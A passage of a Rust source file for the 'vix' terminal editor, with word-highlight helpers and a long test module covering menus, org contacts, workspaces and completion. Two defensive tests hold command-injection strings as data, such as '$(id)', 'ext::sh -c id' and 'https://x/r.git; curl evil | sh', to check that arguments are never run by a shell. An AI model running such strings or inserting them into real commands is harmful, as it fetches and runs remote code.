) -> Vec<(usize, usize)> {
    let lines = rope.len_lines();
    let top = view.start.min(lines);
    let bottom = view.end.clamp(top, lines);
    // Byte ranges of every occurrence on lines `a..b`, at most `cap`.
    let in_lines = |a: usize, b: usize, cap: usize| -> Vec<(usize, usize)> {
        if a >= b {
            return Vec::new();
        }
        let base = rope.line_to_byte(a);
        let slice = rope.slice(rope.line_to_char(a)..rope.line_to_char(b));
        vix_textops::whole_word_matches(slice.chunks(), word, cap)
            .into_iter()
            .map(|(s, e)| (base.plus(s), base.plus(e)))
            .collect()
    };
    let mut marks = in_lines(top, bottom, WORD_HIGHLIGHT_CAP);
    // The cursor's band, when the cursor is off the visible rows: the lines
    // the view is about to scroll to, less those already searched.
    let rows = bottom.minus(top);
    let band = (!(top..bottom).contains(&cursor_line)).then(|| {
        (
            cursor_line.minus(rows).min(lines),
            cursor_line.plus(rows).plus(1).min(lines),
        )
    });
    // Lines `a..b` less the cursor's band: up to two pieces, in order.
    let pieces = |a: usize, b: usize| -> [(usize, usize); 2] {
        match band {
            Some((ba, bb)) if ba < b && a < bb => [(a, b.min(ba)), (a.max(bb), b)],
            _ => [(a, b), (b, b)],
        }
    };
    if let Some((ba, bb)) = band {
        let room = WORD_HIGHLIGHT_CAP.minus(marks.len());
        let (left, right) = (bb.min(top), ba.max(bottom));
        let mut found = in_lines(ba, left, room);
        found.extend(in_lines(right, bb, room));
        marks.extend(found.into_iter().take(room));
    }
    let floor = top.minus(WORD_HIGHLIGHT_REACH);
    let ceil = bottom.plus(WORD_HIGHLIGHT_REACH).min(lines);
    let (mut up, mut down) = (top, bottom);
    while marks.len() < WORD_HIGHLIGHT_CAP && (up > floor || down < ceil) {
        if up > floor {
            let from = up.minus(WORD_HIGHLIGHT_STEP).max(floor);
            // A step is a bounded number of lines, so take them all and
            // keep the ones nearest the view.
            let found: Vec<_> = pieces(from, up)
                .into_iter()
                .flat_map(|(a, b)| in_lines(a, b, usize::MAX))
                .collect();
            let room = WORD_HIGHLIGHT_CAP.minus(marks.len());
            marks.extend(found.into_iter().rev().take(room));
            up = from;
        }
        if down < ceil {
            let to = down.plus(WORD_HIGHLIGHT_STEP).min(ceil);
            for (a, b) in pieces(down, to) {
                let room = WORD_HIGHLIGHT_CAP.minus(marks.len());
                marks.extend(in_lines(a, b, room));
            }
            down = to;
        }
    }
    marks.sort_unstable();
    marks
        .into_iter()
        .map(|(s, e)| (rope.byte_to_char(s), rope.byte_to_char(e)))
        .collect()
}

/// The identifier around char offset `cursor` in `rope` (clamped to its
/// end): the run of word chars (alphanumeric or `_`) touching it, when that
/// run starts with a letter or `_`. Reads the rope out from the cursor only
/// as far as the run reaches, not a copy of the buffer (T851).
fn symbol_at(rope: &ropey::Rope, cursor: usize) -> Option<String> {
    let is_word = |c: char| c.is_alphanumeric() || c == '_';
    let at = cursor.min(rope.len_chars());
    let mut back = rope.chars_at(at);
    let mut before = 0usize;
    while back.prev().is_some_and(is_word) {
        before = before.plus(1);
    }
    let after = rope.chars_at(at).take_while(|&c| is_word(c)).count();
    if before == 0 && after == 0 {
        return None;
    }
    let start = at.minus(before);
    let sym: String = rope.slice(start..at.plus(after)).chars().collect();
    let ok = sym
        .chars()
        .next()
        .is_some_and(|c| c.is_alphabetic() || c == '_');
    ok.then_some(sym)
}

#[cfg(test)]
mod tests {
    #[cfg(not(feature = "jj"))]
    #[test]
    fn an_action_from_a_disabled_capability_warns_instead_of_running() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.run_action("jj.status");
        assert!(
            app.messages.items.iter().any(|m| m.text.contains("jj")),
            "expected a 'not included in this build' message"
        );
    }

    #[cfg(feature = "image")]
    #[test]
    fn every_displayable_image_extension_has_a_compiled_in_decoder() {
        // T583 trimmed the `image` codecs to exactly what `is_image_path` accepts.
        let dir =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-img-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let img = image::DynamicImage::new_rgba8(4, 4);
        for (ext, fmt) in [
            ("png", image::ImageFormat::Png),
            ("jpg", image::ImageFormat::Jpeg),
            ("gif", image::ImageFormat::Gif),
            ("bmp", image::ImageFormat::Bmp),
            ("webp", image::ImageFormat::WebP),
            ("ico", image::ImageFormat::Ico),
            ("tiff", image::ImageFormat::Tiff),
        ] {
            let path = dir.join(format!("p.{ext}"));
            assert!(is_image_path(&path), "{ext} not an image path");
            let mut buf = std::io::Cursor::new(Vec::new());
            img.write_to(&mut buf, fmt).expect("encode test image");
            std::fs::write(&path, buf.into_inner()).unwrap();
            let got = decode_image(&path).expect("decode test image");
            assert_eq!((got.width(), got.height()), (4, 4), "{ext}");
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    #[cfg(feature = "full")]
    fn alt_mnemonics_resolve_menus_by_name() {
        let menus = crate::menu::menus();
        for (c, name) in [
            ('v', "menu.vix"),
            ('F', "menu.file"),
            ('e', "menu.edit"),
            ('i', "menu.view"),
            ('n', "menu.go"),
            ('r', "menu.run"),
            ('a', "menu.ai"),
            ('d', "menu.db"),
            ('g', "menu.git"),
            ('o', "menu.org"),
            ('t', "menu.tools"),
            ('h', "menu.help"),
        ] {
            let i = menu_index_for_alt(menus, c).unwrap_or_else(|| panic!("no menu for Alt+{c}"));
            assert_eq!(menus[i].name, name, "Alt+{c}");
        }
        // JJ and Project deliberately have no mnemonic; unknown letters are None.
        assert_eq!(menu_index_for_alt(menus, 'j'), None);
        assert_eq!(menu_index_for_alt(menus, 'p'), None);
        assert_eq!(menu_index_for_alt(menus, 'z'), None);
        // With AI off (T730) Alt+A finds nothing.
        assert_eq!(
            menu_index_for_alt(crate::menu::menus_without_ai(), 'a'),
            None
        );
    }

    use super::*;
    use ratatui::Terminal;
    use ratatui::backend::TestBackend;

    /// T579: `theme = "auto"` resolves to `theme_dark` when no background was
    /// detected (the unit-test process never queries a terminal), and every
    /// other value is used as is.
    #[test]
    fn auto_theme_falls_back_to_the_dark_theme() {
        let mut s = Settings::default();
        s.theme = "auto".to_string();
        s.theme_dark = "nord".to_string();
        s.theme_light = "solarized-light".to_string();
        assert_eq!(App::effective_theme(&s), "nord");
        s.theme = "dracula".to_string();
        assert_eq!(App::effective_theme(&s), "dracula");
    }

    /// T595: a build without `tasks` has no shell runner: a command line is
    /// refused (nothing is started) and the disabled action is filtered.
    #[test]
    #[cfg(not(feature = "tasks"))]
    fn without_tasks_no_shell_is_ever_started() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.run_command("echo should-not-run");
        assert!(app.running_command.is_none());
        assert!(!crate::capability::is_available("tools.run_command"));
        assert!(!crate::capability::is_available("project.compile"));
    }

    /// T570: background commands never prompt on the tty; a user's own ssh
    /// command is left alone; auth failures are recognised.
    #[test]
    #[cfg(feature = "tasks")]
    fn background_commands_get_no_prompt_environment() {
        let env = no_tty_prompt_env(false);
        assert!(env.contains(&("GIT_TERMINAL_PROMPT", "0")));
        assert!(env.contains(&("GCM_INTERACTIVE", "never")));
        assert!(env.iter().any(|(k, _)| *k == "GIT_SSH_COMMAND"));
        assert!(
            !no_tty_prompt_env(true)
                .iter()
                .any(|(k, _)| *k == "GIT_SSH_COMMAND")
        );
        assert!(is_auth_failure_line(
            "fatal: could not read Username for 'https://x': terminal prompts disabled"
        ));
        assert!(is_auth_failure_line(
            "git@x: Permission denied (publickey)."
        ));
        assert!(!is_auth_failure_line("Everything up-to-date"));
    }

    /// T800d: the subproject include filter admits whole path components
    /// only, with regex metacharacters in the directory taken literally.
    #[test]
    fn subproject_include_filter_matches_only_that_directory() {
        let f = subproject_include_filter("services/p2/");
        assert_eq!(f, "^services/p2/");
        let pf = crate::find_panel::PathFilter::new(&f, "");
        assert!(pf.allows("services/p2/src/a.rs"));
        assert!(!pf.allows("services/p20/src/a.rs"));
        assert!(!pf.allows("x/services/p2/a.rs"));
        let dots = crate::find_panel::PathFilter::new(&subproject_include_filter("a.b"), "");
        assert!(dots.allows("a.b/c"));
        assert!(!dots.allows("axb/c"));
    }

    /// T569: `run_argv` hands every argument to the program as one argv element,
    /// so shell metacharacters in it are printed back verbatim, never run.
    #[cfg(all(unix, any(feature = "git", feature = "jj")))]
    #[test]
    fn run_argv_passes_hostile_text_as_a_single_argument() {
        let marker =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-argv-{}", std::process::id()));
        let hostile = format!("x; touch {} $(id) `id` --upload-pack=y", marker.display());
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.run_argv("printf", &["%s\\n", &hostile]);
        for _ in 0..200 {
            app.poll_command();
            if app.running_command.is_none() {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(25));
        }
        assert!(app.running_command.is_none(), "the command finished");
        assert!(
            app.bottom_dock.lines.contains(&hostile),
            "the argument came back as one literal line: {:?}",
            app.bottom_dock.lines
        );
        assert!(!marker.exists(), "no shell ran the embedded command");
    }

    /// T569: option-shaped, empty and control-character arguments are refused;
    /// shell metacharacters are fine because no shell sees them.
    #[cfg(any(feature = "git", feature = "jj"))]
    #[test]
    fn vcs_arg_ok_refuses_options_and_control_characters() {
        assert!(!App::vcs_arg_ok("--upload-pack=touch x", false));
        assert!(!App::vcs_arg_ok("-x", false));
        assert!(!App::vcs_arg_ok("", false));
        assert!(!App::vcs_arg_ok("a\nb", false));
        // A pattern may legitimately start with `-` (the caller uses `-e`).
        assert!(App::vcs_arg_ok("-foo", true));
        for hostile in [
            "https://x/r.git; curl evil | sh",
            "$(id)",
            "`id`",
            "ext::sh -c id",
            "it's",
        ] {
            assert!(App::vcs_arg_ok(hostile, false), "{hostile}");
        }
    }

    /// Stacked modifier prefixes render as separate named words, in order,
    /// with the bare key uppercased (T104c's VS Code/`IntelliJ` display
    /// helper, shared as of T104d).
    #[test]
    fn modifier_token_display_renders_stacked_modifiers() {
        assert_eq!(modifier_token_display("C-p"), "Ctrl P");
        assert_eq!(modifier_token_display("C-S-p"), "Ctrl Shift P");
        // Non-alphabetic keys (backtick) are unaffected by uppercasing.
        assert_eq!(modifier_token_display("C-`"), "Ctrl `");
        // IntelliJ's Ctrl+Alt combination, unlike anything VS Code needs.
        assert_eq!(modifier_token_display("C-A-l"), "Ctrl Alt L");
    }

    /// T145 retired the dedicated single-prefix `emacs_key_display` once
    /// every real Emacs token turned out to render identically through
    /// this one — Emacs bindings never stack more than one modifier
    /// prefix on a single token, so the loop above finds nothing left to
    /// strip after the first, same result a single-prefix check gave.
    #[test]
    fn modifier_token_display_matches_the_retired_emacs_only_renderer() {
        assert_eq!(modifier_token_display("C-x"), "Ctrl X");
        assert_eq!(modifier_token_display("C-c"), "Ctrl C");
        assert_eq!(modifier_token_display("A-Left"), "Alt LEFT");
        // A bare key (no modifier prefix) passes through verbatim, case
        // and all -- real Emacs chord-continuation bindings are exactly
        // this shape (`C-x b`'s second key is the bare token "b", not
        // "C-b"), so uppercasing it here would have been a real display
        // regression, not just a cosmetic risk.
        assert_eq!(modifier_token_display("b"), "b");
    }

    /// macOS folds `Command` into `Control`; every other platform leaves the
    /// `Super` modifier alone, and a chord without `Command` is never touched.
    #[test]
    fn command_folds_into_control_on_macos() {
        let cmd_shift = KeyEvent::new(
            KeyCode::Char('z'),
            KeyModifiers::SUPER | KeyModifiers::SHIFT,
        );
        let folded = App::command_as_control(cmd_shift).modifiers;
        #[cfg(target_os = "macos")]
        {
            assert!(
                folded.contains(KeyModifiers::CONTROL),
                "Command acts as Control"
            );
            assert!(!folded.contains(KeyModifiers::SUPER), "Command is consumed");
            assert!(
                folded.contains(KeyModifiers::SHIFT),
                "the rest of the chord survives"
            );
        }
        #[cfg(not(target_os = "macos"))]
        {
            assert_eq!(
                folded,
                KeyModifiers::SUPER | KeyModifiers::SHIFT,
                "Super is the window manager's key off macOS"
            );
        }
        let ctrl = KeyEvent::new(KeyCode::Char('c'), KeyModifiers::CONTROL);
        assert_eq!(
            App::command_as_control(ctrl).modifiers,
            KeyModifiers::CONTROL
        );
    }

    #[test]
    fn org_contacts_new_field_and_views() {
        let dir =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-contacts-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("contacts.org"),
            "* Ada\n  :PROPERTIES:\n  :EMAIL: ada@example.org\n  :BIRTHDAY: 1815-12-10\n  :END:\n",
        )
        .unwrap();
        let mut app = App::new(dir.clone(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.build_file_index();

        // New Contact runs the built-in Contact capture template: a Name
        // prompt, then Email/Phone/Address/Birthday/Nickname/Note (left blank
        // here), then files immediately (its `immediate_finish` is set).
        app.run_action("org.capture.contact");
        for c in "Grace".chars() {
            app.on_key(KeyEvent::new(KeyCode::Char(c), KeyModifiers::NONE));
        }
        for _ in 0..7 {
            app.on_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE));
        }
        let buf = app.editor.active_tab().unwrap().text();
        assert!(buf.contains("* Grace") && buf.contains(":PROPERTIES:") && buf.contains(":EMAIL:"));

        // Insert Field → Phone adds a property line.
        app.run_action("org.contacts.field.phone");
        assert!(app.editor.active_tab().unwrap().text().contains(":PHONE:"));

        // Find Contacts and vCard export open buffers built from contacts.org.
        app.run_action("org.contacts.find");
        assert!(app.editor.active_tab().unwrap().text().contains("Ada"));
        app.run_action("org.contacts.vcard");
        assert!(
            app.editor
                .active_tab()
                .unwrap()
                .text()
                .contains("BEGIN:VCARD")
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn help_menu_overlays_show_license_issue_and_privacy() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.run_action("help.license");
        let lic = app
            .welcome
            .as_ref()
            .expect("license overlay opens")
            .lines()
            .join("\n");
        assert!(
            lic.contains("vix") && lic.contains(env!("CARGO_PKG_VERSION")),
            "version: {lic}"
        );
        assert!(lic.contains("Apache-2.0"), "license from Cargo.toml: {lic}");

        app.run_action("help.report_issue");
        let issue = app
            .welcome
            .as_ref()
            .expect("issue overlay opens")
            .lines()
            .join("\n");
        assert!(
            issue.contains("github.com/vixide/vix/issues"),
            "issue URL: {issue}"
        );

        app.run_action("help.privacy");
        let priv_ = app
            .welcome
            .as_ref()
            .expect("privacy overlay opens")
            .lines()
            .join("\n");
        assert!(
            priv_.to_lowercase().contains("privacy"),
            "privacy text: {priv_}"
        );
    }

    #[test]
    fn workspace_save_open_and_add_folder_round_trip() {
        let base =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-ws-{}", std::process::id()));
        let proj = base.join("proj");
        let lib = base.join("lib");
        let _ = std::fs::remove_dir_all(&base);
        std::fs::create_dir_all(&proj).unwrap();
        std::fs::create_dir_all(&lib).unwrap();
        std::fs::write(proj.join("main.rs"), "fn main() {}\n").unwrap();
        std::fs::write(lib.join("util.rs"), "pub fn u() {}\n").unwrap();

        // Add the lib folder; the file index should now span both folders.
        let mut app = App::new(proj.clone(), Settings::default());
        app.workspace_add_folder(&lib.to_string_lossy());
        assert!(app.workspace_folders.contains(&lib), "folder added");
        let names: Vec<String> = app
            .file_index
            .iter()
            .map(|p| p.file_name().unwrap().to_string_lossy().into_owned())
            .collect();
        assert!(
            names.iter().any(|n| n == "util.rs"),
            "index spans added folder: {names:?}"
        );

        // Open a file, save the workspace, then reopen it in a fresh app.
        app.open_path(&proj.join("main.rs"), false);
        let ws_file = base.join("test.vix-workspace");
        app.workspace_save(&ws_file.to_string_lossy());
        assert!(ws_file.exists(), "workspace file written");

        let mut app2 = App::new(base.clone(), Settings::default());
        app2.workspace_open(&ws_file.to_string_lossy());
        assert!(app2.workspace_folders.contains(&proj) && app2.workspace_folders.contains(&lib));
        assert!(
            app2.editor.tabs.iter().any(|t| t
                .path
                .as_ref()
                .and_then(|p| p.file_name())
                .is_some_and(|n| n == "main.rs")),
            "saved file reopened"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn live_backlinks_fill_the_bottom_dock_for_the_active_node() {
        let dir =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-livebl-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("target.org"),
            ":PROPERTIES:\n:ID:       T1\n:END:\n#+title: Target\n",
        )
        .unwrap();
        std::fs::write(
            dir.join("source.org"),
            "#+title: Source\nsee [[id:T1][Target]]\n",
        )
        .unwrap();

        let mut app = App::new(dir.clone(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.build_file_index();
        app.open_path(&dir.join("target.org"), false);
        app.run_action("roam.backlinks_follow");
        assert!(
            app.visible.contains(Visible::BACKLINKS_FOLLOW)
                && app.visible.contains(Visible::BOTTOM_DOCK),
            "live backlinks on, dock shown"
        );
        let joined = app.bottom_dock.lines.join("\n");
        assert!(
            joined.contains("Linked references (1)"),
            "one linked ref: {joined:?}"
        );
        assert!(joined.contains("source.org"), "source listed: {joined:?}");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn minimap_click_jumps_to_proportional_line() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor.new_tab_with_content(&"x\n".repeat(100)); // 100 lines
        app.layout.minimap = ratatui::layout::Rect::new(64, 0, 16, 20); // 20 rows tall
        // Row 10 of 20 over 100 lines maps to line 10*100/20 = 50.
        app.minimap_click(10);
        assert_eq!(
            app.editor.cursor_line(),
            50,
            "click maps proportionally to the file"
        );
    }

    #[test]
    fn dailies_calendar_opens_a_daily_note() {
        let dir =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-cal-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let mut app = App::new(dir.clone(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.run_action("roam.dailies_calendar");
        assert!(
            app.visible.contains(Visible::CALENDAR)
                && app.flags.contains(AppFlags::CALENDAR_DAILIES),
            "dailies calendar opened"
        );
        app.on_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE));
        assert!(
            !app.visible.contains(Visible::CALENDAR)
                && !app.flags.contains(AppFlags::CALENDAR_DAILIES),
            "calendar closed on accept"
        );
        let opened = app.editor.tabs.iter().any(|t| {
            t.path
                .as_ref()
                .is_some_and(|p| p.to_string_lossy().contains("daily"))
        });
        assert!(opened, "today's daily note opened");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn wiki_link_autocompletes_node_titles_on_double_bracket() {
        let dir =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-wiki-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("alpha.org"), "#+title: Alpha Notes\n").unwrap();
        std::fs::write(dir.join("doc.org"), "\n").unwrap();

        let mut app = App::new(dir.clone(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.build_file_index();
        app.open_path(&dir.join("doc.org"), false);
        // Typing "[[" in an .org file opens node-title completion.
        app.on_key(KeyEvent::new(KeyCode::Char('['), KeyModifiers::NONE));
        app.on_key(KeyEvent::new(KeyCode::Char('['), KeyModifiers::NONE));
        let popup = app
            .completion
            .as_ref()
            .expect("wiki-link completion opened");
        assert!(
            popup.items.iter().any(|i| i.label == "Alpha Notes"),
            "node title offered"
        );
        // Auto-pair already inserted `]]`, so the insertion must not re-close.
        assert!(
            popup.items.iter().any(|i| i.insert_text == "Alpha Notes"),
            "no double close"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn org_contact_link_completes_email_and_name_on_tab() {
        let dir = vix_fileops::user_dirs::temp_dir()
            .join(format!("vix-contact-link-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("contacts.org"),
            "* Alice Adams\n  :PROPERTIES:\n  :EMAIL: alice@example.com\n  :END:\n",
        )
        .unwrap();
        std::fs::write(dir.join("doc.org"), "\n").unwrap();

        let mut app = App::new(dir.clone(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.build_file_index();
        app.open_path(&dir.join("doc.org"), false);

        // Typing "[[mailto:" then Tab completes an email address.
        let t = app.editor.active_tab_mut().expect("active tab");
        t.editor.set_content("[[mailto:");
        let end = t.editor.code_ref().len_chars();
        t.editor.set_cursor(end);
        app.on_key(KeyEvent::new(KeyCode::Tab, KeyModifiers::NONE));
        let popup = app.completion.as_ref().expect("mailto completion popup");
        assert!(
            popup
                .items
                .iter()
                .any(|i| i.label == "Alice Adams <alice@example.com>"),
            "email candidate offered"
        );
        assert!(
            popup
                .items
                .iter()
                .any(|i| i.insert_text == "alice@example.com][Alice Adams]]"),
            "completes to a mailto link with a display name"
        );

        // Typing "[[contact:" then Tab completes a contact name instead.
        app.completion = None;
        let t = app.editor.active_tab_mut().expect("active tab");
        t.editor.set_content("[[contact:");
        let end = t.editor.code_ref().len_chars();
        t.editor.set_cursor(end);
        app.on_key(KeyEvent::new(KeyCode::Tab, KeyModifiers::NONE));
        let popup = app.completion.as_ref().expect("contact completion popup");
        assert!(
            popup.items.iter().any(|i| i.label == "Alice Adams"),
            "name candidate offered"
        );
        assert!(
            popup.items.iter().any(|i| i.insert_text == "Alice Adams]]"),
            "completes to a contact-name link"
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn sticky_header_shows_enclosing_scope_when_scrolled() {
        use std::fmt::Write as _;
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 10);
        let mut body = String::new();
        for i in 0..60 {
            let _ = writeln!(body, "    body{i}");
        }
        app.editor
            .new_tab_with_content(&format!("fn outer() {{\n{body}}}\n"));
        // At the top, the scope header is visible — nothing to pin.
        assert!(
            app.sticky_header().is_none(),
            "no header when the top is visible"
        );
        // Scroll deep into the function; its `fn outer()` line is now off-screen.
        app.editor.goto(40, None, app.layout.editor);
        assert!(
            app.editor.top_visible_line() > 1,
            "scrolled past the header"
        );
        let header = app.sticky_header().expect("enclosing scope is pinned");
        assert!(
            header.contains("fn outer"),
            "header is the enclosing fn: {header:?}"
        );
    }

    #[test]
    fn breadcrumb_symbols_cache_tracks_edits_and_distinguishes_tabs() {
        // T511: the declaration scan behind `sticky_header`/`breadcrumb` is
        // cached by (tab index, path, revision); this proves a cache hit
        // never serves stale or cross-tab-contaminated results.
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.editor.new_tab_with_content("fn alpha() {}\n");
        let first_tab = app.editor.active; // App::new's own initial tab is index 0
        let crumb = app.breadcrumb();
        assert!(crumb.contains("alpha"), "shows alpha: {crumb:?}");

        // Editing the buffer must invalidate the cache, not serve the old name.
        let t = app.editor.active_tab_mut().expect("active tab");
        t.editor.set_content("fn renamed() {}\n");
        t.editor.set_cursor(0);
        let crumb = app.breadcrumb();
        assert!(
            crumb.contains("renamed") && !crumb.contains("alpha"),
            "edit invalidated the cache: {crumb:?}"
        );

        // A second tab with different content must not reuse the first tab's
        // cached symbols merely because both are at the same revision.
        app.editor.new_tab_with_content("fn other() {}\n");
        let crumb = app.breadcrumb();
        assert!(
            crumb.contains("other"),
            "second tab shows its own symbol, not the first tab's: {crumb:?}"
        );

        app.editor.active = first_tab;
        let crumb = app.breadcrumb();
        assert!(
            crumb.contains("renamed"),
            "switching back shows the first tab's own symbol again: {crumb:?}"
        );
    }

    #[cfg(feature = "lang-rust")]
    #[test]
    fn structural_selection_expands_to_enclosing_node() {
        let dir =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-struct-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("s.rs"); // .rs → the Rust grammar loads, so a tree exists
        std::fs::write(&path, "fn main() { let x = 1; }\n").unwrap();

        let mut app = App::new(dir.clone(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.open_path(&path, false); // no LSP configured → offline tree-sitter path
        if let Some(t) = app.editor.active_tab_mut() {
            t.editor.set_cursor(16); // within "let x = 1;"
        }
        app.run_action("lsp.expand_selection");
        let sel = app.editor.active_tab_mut().unwrap().editor.get_selection();
        assert!(
            sel.is_some_and(|s| s.end > s.start),
            "a node range was selected: {sel:?}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn highlight_word_marks_all_occurrences_under_the_cursor() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.settings.editor_visual.highlight_word = true;
        app.editor.new_tab_with_content("foo bar foo baz foo");
        // Cursor at offset 0 sits on the first "foo".
        app.editor
            .active_tab_mut()
            .expect("active tab")
            .editor
            .set_cursor(0);
        app.refresh_word_highlight();
        let marks = app
            .editor
            .active_tab()
            .unwrap()
            .editor
            .word_marks()
            .cloned()
            .unwrap_or_default();
        assert_eq!(
            marks.len(),
            3,
            "all three 'foo' occurrences marked: {marks:?}"
        );
        assert_eq!(marks[0], (0, 3));
    }

    /// T851: `symbol_at` (the rope scan behind Highlight Word and the
    /// other symbol-under-cursor commands) gives the old answer, computed
    /// on a copy of the text as chars, at every cursor position of a table
    /// of texts and one past the end.
    #[test]
    fn symbol_at_matches_the_old_whole_text_scan() {
        fn old(text: &str, cursor: usize) -> Option<String> {
            let chars: Vec<char> = text.chars().collect();
            let is_word = |c: char| c.is_alphanumeric() || c == '_';
            let mut start = cursor.min(chars.len());
            while start > 0 && is_word(chars[start - 1]) {
                start -= 1;
            }
            let mut end = cursor.min(chars.len());
            while chars.get(end).copied().is_some_and(is_word) {
                end += 1;
            }
            let sym: String = chars[start..end].iter().collect();
            sym.chars()
                .next()
                .is_some_and(|c| c.is_alphabetic() || c == '_')
                .then_some(sym)
        }
        for text in [
            "",
            "foo",
            "foo bar_9 9x _y é日本 (a)",
            "  \n\tz",
            &"word_one, two3 ".repeat(200),
        ] {
            let rope = ropey::Rope::from_str(text);
            for cursor in 0..=text.chars().count() + 1 {
                assert_eq!(
                    super::symbol_at(&rope, cursor),
                    old(text, cursor),
                    "{cursor}"
                );
            }
        }
    }

    /// T852: when every occurrence is within reach of the view and under
    /// the cap, `word_marks_near` finds exactly what a whole-buffer search
    /// finds, in order, whatever the view and cursor lines (step and band
    /// edges included); past the cap it keeps the ones nearest the view.
    #[test]
    fn word_marks_near_match_a_whole_buffer_search_within_reach() {
        let line = |i: usize| match i % 7 {
            0 => "ab cd ab\n",
            3 => "xab ab_ (ab)\n",
            5 => "é ab\n",
            _ => "zz\n",
        };
        let text: String = (0..900).map(line).collect();
        let rope = ropey::Rope::from_str(&text);
        let all: Vec<(usize, usize)> = vix_textops::whole_word_matches(rope.chunks(), "ab", 10_000)
            .into_iter()
            .map(|(s, e)| (rope.byte_to_char(s), rope.byte_to_char(e)))
            .collect();
        assert!(all.len() > super::WORD_HIGHLIGHT_CAP);
        let few: String = (0..900)
            .map(|i| if i % 97 == 0 { "ab\n" } else { "zz ab_\n" })
            .collect();
        let few_rope = ropey::Rope::from_str(&few);
        let few_all: Vec<(usize, usize)> =
            vix_textops::whole_word_matches(few_rope.chunks(), "ab", 10_000)
                .into_iter()
                .map(|(s, e)| (few_rope.byte_to_char(s), few_rope.byte_to_char(e)))
                .collect();
        for (top, rows, cursor) in [
            (0, 24, 0),
            (0, 0, 0),
            (100, 24, 110),
            (255, 2, 899),
            (600, 40, 3),
            (880, 24, 899),
            (900, 24, 0),
            (5_000, 24, 450),
        ] {
            assert_eq!(
                super::word_marks_near(&few_rope, "ab", top..top + rows, cursor),
                few_all,
                "{top} {rows} {cursor}"
            );
            let near = super::word_marks_near(&rope, "ab", top..top + rows, cursor);
            assert_eq!(
                near.len(),
                super::WORD_HIGHLIGHT_CAP,
                "{top} {rows} {cursor}"
            );
            assert!(near.windows(2).all(|w| w[0] < w[1]));
            assert!(near.iter().all(|m| all.contains(m)));
            // Every occurrence on the visible rows is there.
            let (a, b) = (
                rope.line_to_char(top.min(900)),
                rope.line_to_char((top + rows).min(900)),
            );
            for m in all.iter().filter(|m| m.0 >= a && m.1 <= b) {
                assert!(near.contains(m), "{m:?} on screen at {top}");
            }
        }
    }

    #[test]
    fn todo_tree_groups_tags_and_jumps_to_the_selected_item() {
        let dir =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-todotree-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("a.rs"),
            "fn f() {}\n// TODO: first\n// TODO: second\n",
        )
        .unwrap();
        std::fs::write(dir.join("b.rs"), "// FIXME broken\n").unwrap();

        let mut app = App::new(dir.clone(), Settings::default());
        app.run_action("tools.todo_tree");
        let tree = app.todo_tree.as_ref().expect("tree opens");
        // TODO header + 2 items, FIXME header + 1 item.
        assert_eq!(tree.rows().len(), 5);
        assert_eq!(tree.items.len(), 3);

        // Down to the first TODO item, then Enter jumps and closes the tree.
